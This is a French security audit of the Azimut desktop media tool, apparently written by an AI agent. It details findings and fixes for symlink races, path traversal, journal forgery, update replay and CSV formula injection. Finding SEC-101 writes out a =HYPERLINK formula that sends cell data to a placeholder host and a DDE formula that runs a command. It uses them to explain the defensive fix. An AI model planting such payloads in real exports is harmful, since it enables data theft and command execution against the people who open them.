# Audit de sécurité — Azimut

**Date :** 8–9 décembre 2026
**Périmètre :** arborescence complète — `azimut/`, `packaging/`, `.github/workflows/`, `tests/`, `docs/AUDIT/`
**Version auditée :** arborescence de travail, sans dépôt Git (pas d'empreinte de commit disponible)
**Résultat :** 15 constats corrigés (dont 1 élevé, 5 moyens ; 2 non exécutés ici : CI et Windows),
2 partiellement corrigés, 11 risques résiduels (R-01 et R-05 corrigés depuis, R-04, R-07 et R-11
traités depuis l'audit initial ; voir la mise à jour du 26/12/2026 au §9)

> **Méthode de revue.** Revue complète par l'agent principal, puis deux relectures en lecture seule
> (surfaces UI/launcher, puis chaîne de release et cohérence du rapport). Trois passes d'audit
> indépendant ont ensuite contrôlé les correctifs : elles ont mené à la garde CSV unique
> (`csvutil`), au job `preflight` et à l'attestation dans les jobs de paquet (SEC-114), à la
> revérification de l'installateur (SEC-115) et au test de signature imbriquée (SEC-110). Les
> constats ci-dessous sont reproductibles par les tests cités.

---

## 1. Périmètre et modèle de menace

L'application est un outil de bureau hors ligne (Python 3.11/3.12, PySide6). Elle ne lance aucun serveur
et n'expose aucune API. Les données non fiables qu'elle traite sont :

| Source non fiable | Vecteur |
|---|---|
| Médias choisis par l'utilisateur | décodeurs FFmpeg/FFprobe, ExifTool, Pillow, Qt Multimedia |
| Contenu d'un dossier analysé | noms de fichiers, journaux de quarantaine, manifestes de conversion, playlists |
| Canal de mise à jour | manifeste, signature et binaires servis par GitHub Releases |
| Chaîne de build | PyPI, actions GitHub, binaires FFmpeg et ExifTool |
| Autre compte local / dossier temporaire partagé | verrous, fichiers de sauvegarde, quarantaine |

Hors périmètre : un attaquant qui possède déjà les droits du compte utilisateur (il peut modifier le
code, les préférences et les clés locales) ; le système d'exploitation ; les binaires tiers livrés
(FFmpeg, ExifTool) dont seules l'origine, l'empreinte et les options d'appel sont vérifiées.

Méthode : lecture du code, traçage des flux jusqu'au point sensible, sonde d'exécution pour chaque
constat, correctif, puis test de régression. Pas de fuzzing ni d'instrumentation dynamique.

---

## 2. Résumé des constats

| ID | Constat | Gravité | État |
|---|---|---|---|
| SEC-101 | Injection de formules dans l'export CSV de Scope | Moyenne | Corrigé |
| SEC-102 | Verrou de dossier dans le dossier temporaire partagé (lien symbolique) | Faible | Corrigé |
| SEC-103 | Sauvegarde `_original` écrite à travers un lien symbolique | Faible | Corrigé |
| SEC-104 | Dossier de quarantaine lisible par les autres comptes | Faible | Corrigé |
| SEC-105 | Permission « groupe sans gardien » appliquée à tous les groupes → suppression de la dernière copie | Élevée | Corrigé |
| SEC-106 | Métadonnées de journal de quarantaine forgeables → restauration hors des dossiers analysés | Moyenne | Corrigé |
| SEC-107 | Manifeste de conversion désignant un fichier hors du dossier de sortie → suppression arbitraire | Moyenne | Corrigé |
| SEC-108 | Tube nommé dans un dossier analysé → audit de contenu figé | Faible | Corrigé |
| SEC-109 | Manifeste de conversion non borné, imbrication profonde | Faible | Corrigé |
| SEC-110 | Signature de mise à jour profondément imbriquée → exception non gérée | Faible | Corrigé |
| SEC-111 | Planchers de dépendances antérieurs aux correctifs Qt et cryptography | Durcissement | Corrigé |
| SEC-112 | Journal de quarantaine ou métadonnées en tube nommé → gel de l'interface | Moyenne | Corrigé |
| SEC-113 | Restauration qui supprime des dossiers vides sans rapport | Faible | Corrigé |
| SEC-114 | Attestation de provenance produite dans le job de release, pas dans les jobs de build | Moyenne | Corrigé (non exécuté) |
| SEC-115 | Fenêtre entre la vérification et le lancement de l'installeur de mise à jour | Faible | Corrigé (non exécuté) |
| SEC-116 | Aucune révocation de clé, ordre de rotation piégeux | Information | Partiellement corrigé (R-07, 16/12/2026) |
| SEC-117 | Rejeu d'une ancienne release signée sur un profil neuf | Faible | Partiellement corrigé (R-11, 16/12/2026) |

Gravités : **Élevée** = perte de données ou contournement d'un contrôle explicite avec conséquences
réelles ; **Moyenne** = action possible hors du périmètre prévu, avec une interaction utilisateur ;
**Faible** = déni de service local ou fuite limitée ; **Durcissement** = pas de chemin d'exploitation
démontré dans l'usage actuel ; **Information** = risque documenté, sans correctif local pertinent.

---

## 3. Constats détaillés

### SEC-101 — Injection de formules dans l'export CSV de Scope

**Constat.** `report_csv()` écrivait le nom des dossiers tel quel. Un dossier nommé
`=HYPERLINK("http://exemple/?"&A1)` ou `=cmd|'/C calc'!A0` devient une formule à l'ouverture du CSV
dans un tableur (CWE-1236). Dedup et Rename neutralisaient déjà ce cas ; Scope non.

**Impact.** Exécution de formule ou de commande DDE chez l'utilisateur qui ouvre le rapport, à partir
d'un simple nom de dossier (archive téléchargée, clé USB).

**Correctif.** `csv_safe()` dans `azimut/core/csvutil.py`, appliqué à la colonne « Dossier » :
préfixe `'` devant toute valeur commençant par `=`, `+`, `-`, `@`, tabulation ou retour chariot. La
même fonction remplace désormais les copies locales de Scope, Dedup et Rename : une seule règle, un
seul test.

**Test.** `tests/scope/test_scope.py::test_report_csv_neutralizes_a_formula_in_a_folder_name`.

### SEC-102 — Verrou de dossier dans le dossier temporaire partagé

**Constat.** `folder_lock()` créait `tempfile.gettempdir()/azimut-<empreinte>.lock` avec un nom
prévisible et suivait un lien symbolique placé à cet endroit (CWE-377, CWE-59). Un autre compte local
pouvait faire tronquer ou remplir un fichier choisi par lui, avec les droits de la victime.

**Impact.** Écrasement de fichier arbitraire par un autre compte local ; verrou détourné pour bloquer
ou faire échouer un traitement.

**Correctif.** `azimut/core/fsutil.py` : verrou dans le cache privé de l'utilisateur
(`user_cache_dir()/locks`, créé en `0700`), ouverture `O_NOFOLLOW` avec le mode `0600`, contrôle `fstat`
(fichier régulier) avant toute écriture.

**Tests.** `tests/core/test_paths_prefs_fsutil.py::test_folder_lock_uses_a_private_cache_dir` et
`::test_folder_lock_does_not_follow_a_planted_symlink`.

### SEC-103 — Sauvegarde `_original` écrite à travers un lien symbolique

**Constat.** La copie de sauvegarde `photo.jpg` → `photo_original.jpg` utilisait une copie qui suit la
destination : un lien symbolique préexistant à ce nom faisait écrire les métadonnées dans la cible du
lien (CWE-59).

**Impact.** Écriture arbitraire (contenu d'image) dans un fichier choisi par un autre compte local ou
par le contenu d'un dossier reçu.

**Correctif.** `copy_backup_exclusive()` dans `azimut/modules/tags/engine.py` : ouverture de la
destination en `O_CREAT | O_EXCL`, refus si le nom existe déjà (fichier, lien ou dossier), copie dans le
descripteur ouvert. `workers.py` utilise la même fonction.

**Test.** `tests/tags/test_engine.py::test_backup_copy_never_follows_a_planted_symlink`.

### SEC-104 — Dossier de quarantaine lisible par les autres comptes

**Constat.** Le dossier de quarantaine Dedup était créé avec le mode par défaut (`0777 & ~umask`), donc
souvent `0755` : les photos et vidéos mises en quarantaine restaient lisibles par tout compte local.

**Impact.** Fuite de médias privés vers les autres comptes de la machine.

**Correctif.** Création en `0700` et `chmod 0700` sur un dossier existant, dans
`azimut/modules/dedup/actions.py`.

**Test.** `tests/dedup/test_actions.py::test_quarantine_dir_is_private`.

### SEC-105 — Permission « groupe sans gardien » appliquée à tous les groupes (Dedup)

**Constat.** `apply_groups()` passait `allow_keeperless=options.allow_keeperless` pour toute la passe.
L'option est une permission explicite de supprimer un groupe dont le gardien a disparu **au moment de la
revue**. Si le gardien d'un autre groupe disparaît ou est réécrit entre l'analyse et l'application, ce
groupe devient « sans gardien » à son tour et ses copies sont supprimées — y compris sa dernière copie,
en mode suppression définitive.

**Preuve.** Le test de régression échoue sans le correctif :
`AssertionError: la dernière copie d'un groupe sans gardien valide est conservée`
(fichier supprimé alors que le groupe B n'a jamais été accepté comme sans gardien). Avec le correctif, il
passe.

**Impact.** Perte définitive de la dernière copie d'un média. C'est la promesse centrale de Dedup qui est
rompue. Conditions : mode « supprimer » (pas la corbeille), permission « sans gardien » accordée pour un
autre groupe, gardien disparu entre analyse et application.

**Correctif.** `azimut/modules/dedup/actions.py` :
`allow_keeperless=options.allow_keeperless and not group.kept()` — la permission ne couvre que les
groupes qui n'ont réellement aucun gardien au moment de l'application, jamais un groupe qui en avait un.

**Test.** `tests/dedup/test_actions.py::test_keeperless_permission_does_not_cover_another_group`.

### SEC-106 — Métadonnées de journal de quarantaine forgeables (Dedup)

**Constat.** À la restauration, le confinement des destinations reposait sur `journal.meta.json`, écrit à
côté de `journal.csv`. Les deux fichiers viennent du même dossier, qui peut être une archive ou une clé
USB : rien n'empêchait de fournir les deux avec des racines choisies par l'attaquant. Le journal
n'était alors plus confiné aux dossiers réellement analysés.

**Impact.** Avec un geste de l'utilisateur (« restaurer » sur un dossier reçu), écriture de fichiers
choisis par l'attaquant dans n'importe quel dossier accessible en écriture. Pas d'écrasement (la
restauration refuse une destination existante) et les noms d'exécution automatique sont refusés, mais un
fichier de configuration utilisateur peut être déposé.

**Correctif.** `azimut/modules/dedup/actions.py` : métadonnées version 2 signées en HMAC-SHA256 avec une
clé aléatoire de 256 bits conservée dans `user_data_dir()/dedup_journal.key` (`0600`, `O_NOFOLLOW`,
création exclusive). Les racines ne sont crues que si la signature correspond (elle couvre la liste des
racines, pas les lignes du journal : voir R-10). Un journal non signé,
étranger à la machine ou antérieur à cette version demande une confirmation explicite
(`allow_foreign`), et l'interface signale un journal non vérifiable au lieu de le présenter comme
confiné (`journal_is_trusted` dans `azimut/modules/dedup/window.py`).

**Tests.** `tests/dedup/test_actions.py::test_journal_metadata_is_signed_and_cannot_be_widened` et
`::test_undo_refuses_unauthenticated_metadata_even_with_plausible_roots`.

### SEC-107 — Manifeste de conversion désignant un fichier hors du dossier de sortie (Convert)

**Constat.** `manifest_size_problems()` lisait les clés du manifeste comme des noms relatifs et les
joignait au dossier de sortie, sans vérifier le résultat. Une clé `../../Documents/photo.jpg`, un chemin
absolu ou un lien symbolique sortait du dossier. Le bouton « supprimer les fichiers endommagés » aurait
alors supprimé ce fichier, après une confirmation qui parle de « fichiers de sortie ».

**Preuve.** Une clé `../../hors.txt` était retournée comme fichier de sortie valide.

**Impact.** Suppression définitive d'un fichier arbitraire choisi par l'auteur du manifeste, avec un seul
geste de l'utilisateur. Le manifeste est un fichier du dossier de sortie, donc il peut arriver par une
archive ou une reprise de traitement.

**Correctif.** `_manifest_entry_path()` dans `azimut/modules/convert/engine.py` : rejet des chemins
absolus, des composants `..` et de tout chemin dont la résolution sort du dossier de sortie (liens
symboliques compris).

**Test.** `tests/convert/test_verification.py::test_manifest_cannot_point_outside_the_output_folder`.

### SEC-108 — Tube nommé dans un dossier analysé (Scope)

**Constat.** `full_digest()` ouvrait chaque fichier en lecture bloquante. Un tube nommé (FIFO) nommé
`photo.jpg` dans un dossier analysé bloquait le worker indéfiniment ; le bouton d'annulation restait sans
effet.

**Impact.** Déni de service local : l'audit de contenu ne progresse plus et ne peut pas être annulé.

**Correctif.** `azimut/modules/scope/engine.py` : ouverture `O_NONBLOCK` puis contrôle `fstat` ; tout ce
qui n'est pas un fichier régulier est refusé avant la première lecture.

**Test.** `tests/scope/test_scope.py::test_full_digest_refuses_a_named_pipe`.

### SEC-109 — Manifeste de conversion non borné (Convert)

**Constat.** `load_manifest()` lisait le fichier entier et laissait `json.loads` propager une
`RecursionError` sur une imbrication profonde. Un manifeste de plusieurs gigaoctets ou profondément
imbriqué faisait échouer le lot avec une trace non maîtrisée.

**Impact.** Déni de service local sur une reprise de traitement ; pas d'écriture hors périmètre.

**Correctif.** `azimut/modules/convert/engine.py` : borne `MAX_MANIFEST_BYTES` (8 Mio) avant lecture,
`RecursionError` convertie en `ValueError`, et confinement des clés (SEC-107).

**Test.** `tests/convert/test_verification.py::test_manifest_read_is_bounded_and_survives_deep_nesting`.

### SEC-110 — Signature de mise à jour profondément imbriquée

**Constat.** `verify_signature()` analyse le fichier `.sig` servi par le réseau avec `json.loads` et ne
capturait que `UnicodeDecodeError` et `ValueError`. Sur Python 3.11, imbriquer plus de 1 000 niveaux
déclenche `RecursionError`, qui remonte hors du vérificateur. Sur Python 3.12, le seuil du lecteur C
est proche de 10 000 niveaux : la limite de 4 Kio du `.sig` (2 048 niveaux au plus) rend cette voie
inatteignable, mais la garde reste une défense en profondeur et couvre aussi le manifeste, dont le
plafond de 64 Kio autorise plus de 10 000 niveaux.

**Impact.** Échec non maîtrisé de la vérification de mise à jour. Aucun contournement de signature :
le manifeste reste non vérifié et n'est jamais appliqué.

**Correctif.** `azimut/core/updates/manifest.py` : `RecursionError` capturée dans `verify_signature()` et
`parse_manifest()`, convertie en `SignatureError` / `ManifestError`.

**Test.** `tests/core/test_updates.py` : signature imbriquée refusée, `RecursionError` forcée sur
l'analyse du `.sig` → `SignatureError`, et sur celle du manifeste → `ManifestError`. Les deux gardes
sont donc couvertes sur 3.12 comme sur 3.11.

### SEC-111 — Planchers de dépendances antérieurs aux correctifs

**Constat.** `requirements.txt` et `pyproject.toml` autorisaient des versions antérieures aux correctifs
de deux avis :

| Dépendance | Avis | Version corrigée | Chemin dans Azimut |
|---|---|---|---|
| PySide6 | CVE-2026-118968 (déni de service WAV, `QAudioDecoder`/`QSoundEffect`) | 6.11.3 / 6.12.1 | non atteignable : le seul WAV joué est celui livré avec l'application |
| cryptography | CVE-2026-69247 (oracle PKCS#7) | 50.0.0 | non atteignable : Azimut ne fait que vérifier des signatures Ed25519 |

**Impact.** Aucun chemin d'exploitation démontré aujourd'hui. Le risque augmente avec les évolutions
futures (lecture d'un WAV choisi par l'utilisateur, ajout d'une autre primitive cryptographique).

**Correctif.** Planchers relevés : PySide6 `>=6.12.1,<6.13` (Python 3.12) et `>=6.11.3,<6.12`
(Python 3.11) ; `cryptography>=50`. ExifTool 13.64 et FFmpeg n9.1 étaient déjà figés par
`packaging/binaries.lock.json` avec leur SHA-256.

**Note Pillow.** Pillow 13.0.0 porte CVE-2026-137940 (`ImageMath`), sans version corrigée au
23 décembre 2026. Azimut n'importe pas `ImageMath` : risque résiduel R-02. La CI ignore cet avis
(`--ignore-vuln CVE-2026-137940`) et cette exception doit être retirée dès la sortie de Pillow 13.1.

### SEC-112 — Journal ou métadonnées de quarantaine non réguliers (Dedup)

**Constat.** `journal_is_trusted()` était appelée sur le fil de l'interface avant de lancer le worker.
Elle testait `path.stat().st_size` (qui suit un lien et renvoie 0 pour un tube) puis `read_text()` : un
`journal.meta.json` en tube nommé figeait toute l'interface, et un lien vers `/dev/zero` faisait grossir
la lecture sans fin. `undo_journal()` ouvrait de la même façon un `journal.csv` en tube : le worker
restait bloqué et l'annulation était sans effet.

**Impact.** Gel complet de l'application ou saturation mémoire (déni de service local), à partir d'un
dossier reçu que l'utilisateur ouvre pour annuler une application.

**Correctif.** `_open_regular()` dans `azimut/modules/dedup/actions.py` : ouverture
`O_RDONLY | O_NOFOLLOW | O_NONBLOCK`, contrôle `fstat` (fichier régulier), borne de taille (64 Kio pour
les métadonnées, 64 Mio pour le journal — valeurs déjà annoncées par les constantes du module), puis
lecture. Utilisé par `_journal_roots()` et `undo_journal()`.

**Test.** `tests/dedup/test_actions.py::test_journal_named_pipe_is_refused_without_freezing`.

### SEC-113 — La restauration supprimait des dossiers vides sans rapport (Dedup)

**Constat.** Après restauration, `undo_journal()` parcourait **tout** `journal.parent` avec `os.walk` et
supprimait chaque sous-dossier vide. Un journal copié à la racine d'un dossier existant faisait donc
disparaître les dossiers vides de ce dossier.

**Impact.** Suppression inattendue de dossiers vides (aucun fichier). Aucun contenu perdu, mais l'effet
sort du périmètre annoncé.

**Correctif.** La restauration ne retire que les parents des fichiers effectivement restaurés, du plus
profond au plus haut, et s'arrête à `journal.parent`.

**Test.** `tests/dedup/test_actions.py::test_undo_leaves_unrelated_empty_folders_alone`.

### SEC-114 — Attestation de provenance dans le mauvais job (CI)

**Constat.** `attest-build-provenance` s'exécutait dans le job `release`, sur des artefacts téléchargés.
L'attestation décrivait donc le job de publication, pas les jobs `package` qui ont compilé les binaires :
elle ne prouvait pas la provenance de construction annoncée.

**Impact.** La propriété de chaîne d'approvisionnement revendiquée n'était pas celle obtenue.

**Correctif.** `.github/workflows/build.yml` : permissions `id-token: write` et `attestations: write` sur
le job `package`, attestation de `release/*` **avant** `upload-artifact`, suppression de l'étape et des
deux permissions dans le job `release`. Un job `preflight` vérifie, avant tout paquet, que le tag est un
ancêtre de la branche par défaut (aucune action sur un push de branche). Limite explicite : un tag qui
modifie le workflow peut retirer ce contrôle. La barrière réelle reste la protection des tags `v*`
(création réservée) et l'approbation de l'environnement « release ». Syntaxe YAML validée ; le workflow
n'a pas été exécuté ici.

### SEC-115 — Fenêtre entre vérification et lancement de l'installeur

**Constat.** `--apply-update` vérifiait la taille et le SHA-256 de l'installeur, attendait jusqu'à 30 s
la fermeture d'Azimut, puis lançait le fichier sans le revérifier. Un processus du même compte pouvait
le remplacer pendant l'attente.

**Impact.** Faible : le cache est propre à l'utilisateur, donc un attaquant a déjà ses droits. La
propriété « l'installeur lancé est celui qui a été vérifié » n'était cependant pas garantie.

**Correctif.** `azimut/launcher/cli.py` : nouvelle vérification `verify_file()` après
`_wait_for_process_exit()`, avant `os.startfile`, avec un message d'erreur sur la sortie standard.
Chemin Windows uniquement, non exécuté ici.

**Test.** `tests/launcher/test_cli_updates.py::test_apply_update_rechecks_the_installer_after_the_wait`
(le fichier est remplacé pendant l'attente simulée : rien n'est lancé, code 2).

### SEC-116 et SEC-117 — traités le 16/12/2026

**SEC-116 (R-07) — partiellement corrigé.** La rotation de clé est outillée : `verify_signature()`
accepte jusqu'à quatre signatures ; `sign_update_manifest.py` garde les champs historiques
`key_id`/`signature` à la racine (lus par les clients ≤ 0.3.3) et ajoute les autres clés dans
`signatures` ; le workflow signe avec l'ancienne puis la nouvelle clé via
`AZIMUT_UPDATE_PREVIOUS_SIGNING_KEY`. La procédure en trois étapes (publier la clé publique, signer
avec les deux clés, retirer l'ancien secret puis l'ancienne clé de `keys.py`) est documentée dans
`keys.py` et `RELEASING.md`. Limite : il n'existe pas de liste de révocation signée ; retirer une clé
de `keys.py` ne la révoque que pour les nouvelles versions. Les clients déjà installés qui ne
connaissent pas encore la nouvelle clé restent dépendants de l'ancienne jusqu'à leur mise à jour.
**Tests :** `tests/core/test_updates.py::test_dual_signature_keeps_legacy_fields_readable_by_old_clients`,
`tests/packaging/test_update_manifest.py::test_sign_manifest_many_keeps_the_legacy_fields_for_old_clients`.

**SEC-117 (R-11) — partiellement corrigé.** Le workflow passe `--min-client` depuis la variable de
dépôt `AZIMUT_MIN_CLIENT`. Cette variable est vide par défaut : `ManualUpdateRequired` ne s'active
que lorsqu'elle est définie. `make_update_manifest.py` refuse une valeur supérieure à la version
publiée et `UpdateService.check()` lève `ManualUpdateRequired` pour un client trop ancien. Le
mécanisme `updates.highest_seen`, antérieur à ce correctif, mémorise la version la plus haute lors
des contrôles effectués. `published_at` est désormais obligatoire dans le manifeste et comparé à
`updates.highest_published_at` : toute release dont la date est antérieure à une date déjà vue est
ignorée, même si sa version est supérieure. La version et la date sont enregistrées dès le premier
contrôle valide, y compris quand la version est ignorée ou déjà installée. Un manifeste sans
`published_at` (ou avec une date invalide) est refusé ; une date enregistrée corrompue bloque le
contrôle et est réparée, et une date future de plus de 24 h est ignorée sans être mémorisée.
Limite restante : sur un profil vierge, le tout premier manifeste signé reçu fixe la référence
(confiance au premier contact) ; un rejeu lors de ce tout premier contrôle n'est pas détectable
localement. `AZIMUT_MIN_CLIENT` ne le détecte pas non plus, car un ancien manifeste rejoué porte
son propre `min_client` (souvent absent). Une source de fraîcheur externe ou un `min_client`
obligatoire dans tous les manifestes serait nécessaire.
**Tests :** `tests/packaging/test_update_manifest.py::test_min_client_cannot_exceed_the_release_version`,
`tests/packaging/test_update_manifest.py::test_build_manifest_requires_and_normalizes_the_publication_date`,
`tests/core/test_updates.py::test_a_too_old_client_is_asked_to_update_manually`,
`tests/core/test_updates.py::test_a_version_older_than_the_high_water_mark_is_not_replayed`,
`tests/core/test_updates.py::test_first_legitimate_check_pins_published_at_then_rejects_older_replay`,
`tests/core/test_updates.py::test_first_contact_accepts_the_first_signed_manifest_without_local_reference`,
`tests/core/test_updates.py::test_an_older_published_at_is_ignored_even_with_a_higher_version`,
`tests/core/test_updates.py::test_manifest_requires_a_valid_publication_date`.

---

## 4. Ce qui a été vérifié et jugé solide

**Mise à jour.** Manifeste signé en Ed25519, vérifié **avant** toute analyse JSON ; identifiant de clé
imposé ; nom d'asset confiné et schéma borné ; URL d'asset limitée aux hôtes GitHub autorisés et
revalidée après redirection ; HTTPS ; taille bornée ; téléchargement en `.part`, SHA-256, `os.replace` ;
relance `--apply-update` qui re-vérifie la taille et le SHA-256 d'un `.exe` confiné au cache (la signature
a été vérifiée en amont, au contrôle de mise à jour). Une clé absente ou invalide fait échouer la release
avant publication.

**Binaires tiers.** `binaries.lock.json` fige version, URL et SHA-256 ; extraction refusée hors du
dossier cible (traversée de chemins, liens) ; sommes vérifiées avant installation ; `--allow-unpinned`
est explicite et refuse d'écrire le verrou.

**ExifTool.** Arguments passés par fichier d'arguments ; rejet des sauts de ligne et des chemins
relatifs ; une valeur qui commence par `-` ne peut pas devenir une option ; noms affichés via
`plain_tooltip` (texte brut, pas de HTML).

**FFmpeg/FFprobe.** `-protocol_whitelist file` et préfixe `file:` sur toutes les entrées, y compris les
aperçus et les sondes ; pas de `shell=True`.

**Dedup.** Nouvelle empreinte du gardien avant suppression définitive (taille, date, contenu) ; journal
écrit avant déplacement ; source de restauration confinée au dossier de quarantaine ; destinations
existantes refusées ; noms d'exécution automatique refusés ; taille et nombre de lignes du journal
bornés (`MAX_JOURNAL_BYTES`, `MAX_JOURNAL_ROWS`).

**Scope / Rename / Takeout.** Aucune écriture hors du dossier de sortie ou de la quarantaine ; CSV
neutralisé (Scope, Rename, Dedup) ; HTML échappé ; restauration de noms par journal propre à l'outil ;
verrou de dossier pris avant toute modification.

**Processus.** Aucun `shell=True`, `eval`, `exec`, `pickle` sur des données non fiables. Processus
externes tués en groupe (`taskkill /T` sous Windows, groupe de processus ailleurs) ; sorties plafonnées.

**CI et release.** Actions épinglées par SHA ; `permissions: contents: read` par défaut ; `pip-audit`
bloquant ; artefacts signés après construction ; attestation de provenance produite dans chaque job de
paquet, avant l'envoi des artefacts ; contrôle d'ascendance du tag avant les paquets (`preflight`) et
refait dans le job de release ; job de release séparé, sans secret avant l'étape de signature ;
dépendances de signature installées avec `--require-hashes`. Un tag qui modifie le workflow reste
maître de ses propres étapes : seules la protection des tags et l'approbation de l'environnement
ferment ce cas.

---

## 5. Risques résiduels

| ID | Risque | Recommandation |
|---|---|---|
| R-01 | Le job de build installe les dépendances PyPI sans empreintes avant de signer les artefacts. Un paquet PyPI compromis entrerait dans le binaire signé. | **Corrigé** : le job de build installe `requirements-build.lock.txt` avec `--require-hashes` (et `--only-binary=:all:` hors macOS Intel) ; `requirements-build.txt` sert à `pip-audit`. |
| R-02 | Pillow 13.0.0 : CVE-2026-137940 sans version corrigée au 23/12/2026 ; `ImageMath` n'est pas utilisé, mais le décodeur d'images reste exposé aux bombes de décompression (mémoire). La CI ignore cet avis avec `--ignore-vuln CVE-2026-137940`. | Relever le plancher dès la sortie du correctif et retirer l'exception CI ; garder la limite de pixels. |
| R-03 | L'archive de diagnostic expurge les préférences (chemins remplacés), mais contient les journaux bruts et le chemin des binaires. | Prévenir l'utilisateur avant partage ; proposer une anonymisation des journaux. |
| R-04 | `AZIMUT_RELEASE_GATE` est une simple variable : elle ne prouve pas une approbation. La barrière réelle est la règle de reviewers de l'environnement GitHub, non auditable depuis le code. De même, un tag `v*` peut modifier le workflow qu'il exécute : le contrôle d'ascendance ne protège que le workflow du dépôt. | **Fait (11/12/2026)** : la protection des tags `v*` est active (ruleset « Tags de version (v*) », création, déplacement et suppression réservés à l'administration du dépôt) et la règle de reviewers est en place sur l'environnement `release` ; les deux sont documentées dans RELEASING.md. |
| R-05 | Scope lit un fichier atteint par un lien symbolique placé dans un dossier analysé (lecture seule, empreinte). | **Corrigé** : `open_regular()` (`O_NOFOLLOW`, fichier régulier) est utilisé par `full_digest` et `image_signature` de Scope ; test `tests/scope/test_scope_robustesse.py::test_symlinks_are_refused_by_exact_and_visual_fingerprints`. |
| R-06 | Le verrou de dossier reste optionnel : un traitement sans verrou peut entrer en concurrence avec un autre. | Verrouiller par défaut dans tous les modules. |
| R-07 | Aucune révocation de clé : une clé compromise reste valide jusqu'à une rotation publiée. L'ordre de rotation est piégeux : signer avec la nouvelle clé avant qu'une version contenant sa clé publique soit installée fait refuser les mises à jour par les anciens clients. | **Partiellement fait (16/12/2026)** : rotation en deux temps outillée (détail en SEC-116) ; révocation par retrait de la clé de `keys.py`, effective seulement pour les nouvelles versions. |
| R-08 | FFmpeg peut suivre des références locales d'une playlist fabriquée (`concat`, HLS) : `-protocol_whitelist file` autorise le protocole `file`, donc un média peut intégrer un autre fichier local au résultat. Aucun envoi réseau, aucun canal d'exfiltration automatique. | Rejeter les formats détectés `concat`/`hls` avant conversion, ou tester ce cas et le documenter. |
| R-09 | Les fichiers de préférences et d'historique sont des JSON modifiables par l'utilisateur. | Hors périmètre : un attaquant avec les droits du compte peut aussi modifier le code. |
| R-10 | Un journal de quarantaine antérieur à la version 2 (sans signature) demande une confirmation, mais rien ne distingue visuellement un journal forgé d'un journal ancien. La signature couvre la liste des racines, pas les lignes du journal : un `journal.meta.json` authentique copié depuis une autre quarantaine de la même machine confine un journal forgé à ces racines. | Migration assistée : signer les journaux existants au premier lancement. Étudier une signature du contenu du journal, pas seulement des racines. |
| R-11 | Rejeu : sur un profil neuf, la préférence `updates.highest_seen` n'existe pas et `published_at` n'est pas comparé. Une compromission du canal GitHub (sans la clé) peut rejouer une ancienne release signée, plus récente que la version installée. `--min-client` n'est jamais passé par le workflow : `ManualUpdateRequired` est inopérant en production. |   **Fait (27/12/2026)** : catalogue signé de fraîcheur obligatoire et fail-closed, re-signé toutes les douze heures sur `update-catalog-data` ; `--min-client` câblé via `AZIMUT_MIN_CLIENT` (variable vide par défaut) et `published_at` obligatoire comparé à `updates.highest_published_at` ; une date antérieure est ignorée, et version/date sont enregistrées dès le premier contrôle valide, même si la version est ignorée ou déjà installée (détail en SEC-117). Depuis la relance du 27/12/2026, le catalogue signé de fraîcheur est obligatoire par défaut : catalogue ou signature absents (`catalog_missing`), catalogue périmé ou futur (`catalog_stale`/`catalog_future`) et signature/liaison invalide bloquent la vérification ; le flux Atom non signé n'est plus un repli. Les releases restant immuables, le catalogue est publié sur la branche `update-catalog-data` dès la release puis re-signé toutes les douze heures par le workflow planifié `refresh-update-catalog`. Limites : le flux Atom est encore utilisé pour lister les anciennes versions (sans décider d'une mise à jour), et `AZIMUT_MIN_CLIENT` ne couvre pas un ancien manifeste rejoué qui porte son propre `min_client`. |

---

## 6. Limites de l'audit

- Revue statique et tests locaux uniquement : pas de fuzzing, pas d'analyse dynamique, pas de test
  d'intrusion réseau.
- Exécution sur macOS seulement. Les branches Windows (registre, `taskkill`, chemins UNC) et Linux n'ont
  pas été exécutées ici.
- Les binaires FFmpeg et ExifTool n'ont pas été audités : seules leur origine, leur empreinte et leurs
  options d'appel le sont.
- L'interface a été revue au niveau des points d'entrée et de sortie (affichage, confirmations), pas
  écran par écran.
- Suite complète : lancée en un processus (1 501 tests collectés, 1 désélectionné), elle n'a pas été
  menée à son terme. Les tests Qt hors écran (styles, animations, fenêtre d'accueil) deviennent très
  lents après 50 % ; deux tests hors périmètre y ont échoué en session longue puis passent seuls
  (65 passed). Les sous-ensembles du §7 couvrent tout le reste.
- `tests/scope` : 85 tests passent, 1 désélectionné. `test_scope_swap_icon_follows_the_theme` passe
  seul (11 s) mais reste bloqué quand il suit les autres tests d'interface hors écran (état Qt
  accumulé) ; il est antérieur à l'audit. `test_tips_tabs_reuse_the_glass_capsule_animation` échoue
  seul comme en session (animation encore active après 350 ms), hors périmètre de l'audit.
- La CI et le chemin Windows n'ont pas été exécutés : la modification du workflow de release (SEC-114)
  et la revérification de l'installateur (SEC-115) n'ont été contrôlées que par leur syntaxe et leurs
  tests locaux.

---

## 7. Vérifications exécutées

| Commande | Résultat |
|---|---|
| `ruff check` sur les fichiers modifiés | All checks passed |
| `pytest tests/dedup/test_actions.py tests/convert/test_verification.py` | 37 passed |
| `pytest tests/dedup tests/core tests/tags tests/rename tests/takeout tests/packaging` | 577 passed, 1 skipped |
| `pytest tests/scope/test_scope.py -k "content_audit or full_digest or named_pipe or csv"` | 16 passed |
| `pytest tests/scope` (hors test de thème) | 85 passed, 1 deselected (166 s) |
| `pytest tests/scope/test_scope.py::test_scope_swap_icon_follows_the_theme` | 1 passed |
| `pytest tests/ui/test_dedup_groups.py tests/ui/test_sec002_plaintext.py tests/ui/test_widgets.py tests/ui/test_updates_ui.py tests/launcher/test_registry.py` | 118 passed |
| `pytest tests/core/test_updates.py tests/packaging/test_update_manifest.py` | 62 passed |
| `pytest tests/launcher/test_welcome_dialog.py tests/packaging/test_fetch_binaries_lock.py` | 65 passed (seuls) |
| `pytest tests/packaging tests/rename tests/tags tests/takeout` + launcher (sauf atlas, accueil) | 257 passed, 1 failed hors périmètre |
| Suite complète en un processus | non terminée : lenteur Qt hors écran (voir §6) |
| `pytest tests/dedup/test_actions.py tests/ui/test_notification.py` | 47 passed |
| `pytest` dedup, rename, CLI, notification + sélection Scope CSV/contenu | 117 passed, 65 deselected |
| Validation YAML de `.github/workflows/build.yml` | OK |
| Test SEC-105 sans le correctif | 1 failed (dernière copie supprimée) — correctif restauré |

---

## 8. Fichiers modifiés

| Fichier | Changement |
|---|---|
| `azimut/modules/dedup/actions.py` | SEC-104, SEC-105, SEC-106 (HMAC, clé locale, bornes), SEC-112, SEC-113 |
| `azimut/modules/dedup/window.py` | Journal vérifié avant affichage comme confiné ; info-bulle en texte brut |
| `azimut/modules/convert/engine.py` | SEC-107, SEC-109 |
